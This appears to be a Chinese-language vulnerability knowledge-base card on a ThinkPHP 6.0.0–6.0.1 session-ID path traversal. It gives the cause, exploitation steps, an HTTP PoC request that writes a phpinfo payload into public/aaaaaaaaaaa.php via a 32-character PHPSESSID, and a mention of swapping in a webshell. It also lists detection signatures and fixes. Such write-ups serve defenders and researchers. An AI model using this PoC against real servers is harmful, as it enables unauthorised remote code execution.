---
id: web-php-framework-thinkphp6-session-id-path-traversal-file-write
title: ThinkPHP 6.0.0-6.0.1 会话 ID 路径穿越任意文件写入：32 位 PHPSESSID 拼入 sess_ 文件名写入 public 目录
type: scenario
domain: web
path: web/php/framework
technique: thinkphp6-session-id-traversal-arbitrary-file-write
tags:
- php
- thinkphp
- session
- path-traversal
- arbitrary-file-write
- rce
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
affected_versions: ThinkPHP 6.0.0-6.0.1
verification:
  verified_by: verifier-V970
  verified_at: '2026-11-20T15:31:16+08:00'
  notes: '已对照原文全文与 13 张图片核对：图01 composer.json 固定 topthink/framework 6.0.1；图03 由 6.0.4 降级 6.0.1；图05 Burp 请求 GET /tp6/public/?a=a&b=123<?php phpinfo();?>，Cookie PHPSESSID=/../../../public/aaaaaaaaaaa.php，响应 Set-Cookie 回显 %2F..%2F..%2F..%2Fpublic%2Faaaaaaaaaaa.php；图07 访问 public/aaaaaaaaaaa.php 顶部为序列化会话串并执行 phpinfo（PHP 7.4.1）；图09 Finder 显示 public 下出现 aaaaaaaaaaa.php；图11 官方修复 commit 1bbe750 在 setId 增加 ctype_alnum()，原判断为 is_string() && strlen()===32 ?  : md5(...)；图15 SessionInit 取 var_session_id/PHPSESSID 并 setId；图17 Store.php protected $name=''PHPSESSID''；图19 save() 用 getId() 交 handler->write；图21 File::write 调 getFileName($sessID,true)；图23 getFileName 无 prefix 时 name=''sess_''.$name 并 mkdir(0755,true)；图25 writeFile 为 file_put_contents LOCK_EX。受影响版本按原文''影响版本：ThinkPHP6.0.0-6.0.1''已 set-versions。修正卡内穿越构造：原文 PHPSESSID 实为带前导 ''/'' 的 /../../../public/aaaaaaaaaaa.php（1+9+7+11+4=32 字符），前导 / 使 sess_ 成为独立目录、三个 .. 全部生效；原卡写成无前导 / 的 ../../../public/aaaaaaaaaaaa.php，会因首个 .. 与 sess_ 粘成字面目录 sess_.. 而少回溯一层、落点变为
    runtime/public，已一并修正原理、步骤、PoC 与检测特征。dedup 全为 related/new（top1 cosine 0.90，非同链），dup-scan 无涉及。'
url: /docs/web/php/framework/web-php-framework-thinkphp6-session-id-path-traversal-file-write/
draft: false
kb_aliases:
- ThinkPHP6 任意文件写入
- ThinkPHP 6.0.1 文件写入
- PHPSESSID 路径穿越
- sess_ 文件名穿越
- Session Store setId 漏洞
- ThinkPHP session 文件写入 getshell
---

## 一句话结论

应用启用 SessionInit 中间件时，ThinkPHP 6.0.0–6.0.1 的 `Store::setId()` 只对「长度不等于 32 的会话 ID」做 md5，恰好 32 字符的 `PHPSESSID` 会被原样用作会话文件名的一部分；把形如 `/../../../public/<name>.php` 的穿越字符串补足到恰好 32 字符放进 Cookie 后，`File::getFileName()` 拼出 `runtime/session/sess_/../../../public/<name>.php`，`mkdir(..., true)` 先创建 `sess_` 目录，路径解析中 `sess_` 后的三个 `..` 逐级回到应用根，`file_put_contents` 最终把序列化会话内容写入 Web 可访问的 `public/<name>.php`，其中可控的 session 值（如 `<?php ...?>`）被 PHP 执行。

## 原理

- **会话 ID 来源客户端**：`SessionInit` 中间件在 `session.var_session_id` 为空时执行 `$sessionId = $request->cookie($cookieName)`，`$cookieName` 来自 `Store::$name`，默认就是 `PHPSESSID`，随后 `$this->session->setId($sessionId)`。
- **setId 的长度分支**：`Store::setId()` 原文为 `$this->id = is_string($id) && strlen($id) === 32 ? $id : md5(microtime(true) . session_create_id());`。只要客户端提供恰好 32 字符的字符串，服务端就不再生成随机 ID，直接信任。
- **文件名拼接**：`Store::save()` 取 `getId()` 并把序列化后的 session 数据交给 handler；`File::write()` 调 `getFileName($sessID, true)`。无 prefix 时 `$name = 'sess_' . $name`，`$filename = $this->config['path'] . $name`（path 默认 `runtime/session/`），随后 `dirname($filename)` 不在则 `mkdir($dir, 0755, true)`，最后 `file_put_contents($filename, $content, LOCK_EX)`。
- **穿越为何成立**：`runtime/session/sess_/../../../public/x.php` 中 `sess_` 只是前缀拼接出的普通目录名；`mkdir(..., true)` 会先创建 `sess_`，随后路径解析中三个 `..` 依次回到 `runtime/session`、`runtime`、应用根，再进入 `public/`。若会话 ID 不带前导 `/`（如 `../../../public/x.php`），首个 `..` 会与 `sess_` 粘成字面目录名 `sess_..`，只剩两个有效 `..`，落点变为 `runtime/public/x.php`；此时需用四个 `../`（如 `../../../../public/xxxxxxxxx.php`）或加前导 `/` 才能回到应用根。`../` 数量需按会话目录深度调整（默认 `runtime/session` 需 3 个有效回溯）。
- **内容可控**：写入的是 `serialize($_SESSION)` 的结果。演示应用 `session($a,$b)` 把请求参数原样作为键值写入，`b=123<?php phpinfo();?>` 落盘后文件内容含 `a:1:{s:1:"a";s:22:"123<?php phpinfo();?>";}`，PHP 解析时执行 `<?php ... ?>` 片段；真实应用中需找到能把攻击者输入写入 session 的入口（验证码、购物车、用户资料等）。
- **修复**：官方 commit 1bbe750 在 `setId()` 的判断中加入 `ctype_alnum($id)`，即只有 32 位且全字母数字的 ID 才跳过 md5，含 `/`、`.` 等穿越字符的 ID 一律被 md5 重写。

## 触发条件

- ThinkPHP 6.0.0–6.0.1；应用启用 `think\middleware\SessionInit`（TP6 默认不开启，需业务使用 session）。
- `session.var_session_id` 为空（默认），会话 ID 取自 `PHPSESSID` Cookie；PHP 7.1+（TP6 要求）；使用 File 会话驱动且 `runtime/session` 可写。
- 攻击者控制 PHPSESSID 且能通过某功能把可控内容写入 session；`public` 目录可写（Web 应用常态）。

## 利用步骤

1. 确认目标使用 TP6 且启用 session：任意请求响应出现 `Set-Cookie: PHPSESSID=...`。
2. 构造 32 字符会话 ID：原文用前导 `/`（1 字符）+ `../../../`（9 字符）+ `public/`（7 字符）+ 文件名主体（11 字符）+ `.php`（4 字符）= 32，例如 `/../../../public/aaaaaaaaaaa.php`；前导 `/` 使 `sess_` 成为独立目录，三个 `..` 全部生效。若不带前导 `/`，首个 `..` 会与 `sess_` 粘连，需改为 `../../../../public/` + 9 字符文件名 + `.php`（12+7+9+4=32）。总长度必须恰好 32，长度不符会被 md5 化、文件名不再可控。
3. 触发会写 session 的请求，并在值中放入 PHP 代码（演示应用为 `?a=a&b=123<?php phpinfo();?>`），Cookie 携带上述 PHPSESSID。
4. `mkdir` 创建 `runtime/session/sess_` 后文件写入 `public/<name>.php`；响应的 Set-Cookie 会回显 URL 编码后的会话 ID，可用于确认。
5. 访问 `http://target/public/<name>.php`，PHP 代码执行（演示为 phpinfo，可换任意 webshell）。

## PoC

```http
GET /public/?a=a&b=123<?php%20phpinfo();?> HTTP/1.1
Host: target
Cookie: PHPSESSID=/../../../public/aaaaaaaaaaa.php
```

```text
落盘路径：runtime/session/sess_/../../../public/aaaaaaaaaaa.php
实际写入：public/aaaaaaaaaaa.php
文件内容示例：a:1:{s:1:"a";s:22:"123<?php phpinfo();?>";}
```

说明：PHPSESSID 必须恰好 32 字符（原文示例 1+9+7+11+4=32，前导 `/` 不可省略），否则会被 md5；`../` 层数按部署的会话目录深度调整。演示应用 `session($a,$b)` 直接写键值，真实应用需找到可控 session 写入点。原文环境 PHP 7.4.1 + ThinkPHP 6.0.1。

## 变体与关联

- 若配置了 `session.var_session_id`，会话 ID 可从该请求参数而非 Cookie 传入，绕过只检查 Cookie 的场景。
- 内容控制变体：利用验证码、购物车、用户资料、flash 数据等把 PHP 代码写入 session 值；键名可能受应用约束。
- 关联：[[web-php-rce-session-id-content-command]]（session_id 值直接进 system/include 的 sink，不落盘）；[[web-php-framework-thinkphp-5x-session-key-include-base64-strrev-rce]]（TP5 session 键包含）；[[web-php-deserialization-thinkphp6-cachestore-file-set-filter-base64-webshell]]（TP6 缓存文件写 webshell，另一入口）。
- 边界：升级到修复版本（6.0.2+）、`ctype_alnum` 校验生效、session 驱动非 File、`runtime` 与 `public` 不在同一可写文件系统时失效。

## 检测与防御

- 检测：PHPSESSID 等会话 Cookie 出现 `../`、前导 `/`、非字母数字字符或低熵固定串；Set-Cookie 回显含路径的会话 ID；`runtime/session` 下出现空的 `sess_` 目录（正常应为 `sess_<32位hex>` 文件）；public 目录新增 PHP 文件；请求同时出现 session 写值与穿越型 Cookie。
- 防御：升级 ThinkPHP 6.0.2+（含 ctype_alnum 修复）；登录后 `session_regenerate_id`；开启 `session.use_strict_mode`；不配置可控的 `var_session_id`；限制 runtime 与 public 目录权限；WAF 拦截 Cookie 中的 `../`；上传/写入目录禁止脚本执行。
